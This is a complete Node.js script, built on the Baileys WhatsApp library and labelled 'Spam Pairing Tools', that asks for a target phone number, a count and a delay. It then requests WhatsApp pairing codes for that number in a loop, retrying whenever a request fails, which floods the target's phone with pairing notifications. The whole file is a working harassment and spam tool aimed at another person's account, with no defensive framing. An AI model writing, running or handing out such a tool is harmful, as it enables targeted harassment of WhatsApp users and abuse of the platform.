const { default: makeWASocket, useMultiFileAuthState } = require("@whiskeysockets/baileys");
const pino = require("pino");
const readline = require("readline");

const question = (text) => {
    const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
    return new Promise((resolve) => rl.question(text, ans => { rl.close(); resolve(ans); }));
};

async function start() {
    const { state, saveCreds } = await useMultiFileAuthState("session");
    const sock = makeWASocket({
        logger: pino({ level: "silent" }),
        printQRInTerminal: false,
        auth: state,
        browser: ["Ubuntu", "Chrome", "20.0.04"]
    });

    if (!sock.authState.creds.registered) {
        console.log("┏━━━━━━━━━━━❐");
        console.log("┃  Author : DzaaCantRead");
        console.log("┃  Spam Pairing Tools");
        console.log("┃  Be respectful when using.");
        console.log("┗━━━━━━━━━━━❐\n");

        const phone = await question(" ⭔ Target number : ");
        const jumlah = parseInt(await question(" ⭔ Amount of spam : "));
        const delay = parseInt(await question(" ⭔ Delay (ms) : "));

        console.log("\nStart sending pairing code.\n");
        for (let i = 1; i <= jumlah; i++) {
            try {
                let code = await sock.requestPairingCode(phone);
                code = code?.match(/.{1,4}/g)?.join("-") || code;
                console.log(`[${i}] Pairing Code: ${code}`);
                if (i < jumlah) await new Promise(res => setTimeout(res, delay));
            } catch (err) {
                console.log(`[${i}] Error: ${err.message || err}`);
                console.log("Mengulang request...\n");
                i--;                 
                await new Promise(res => setTimeout(res, 1000));
            }
        }
    }

    sock.ev.on("creds.update", saveCreds);
}

start();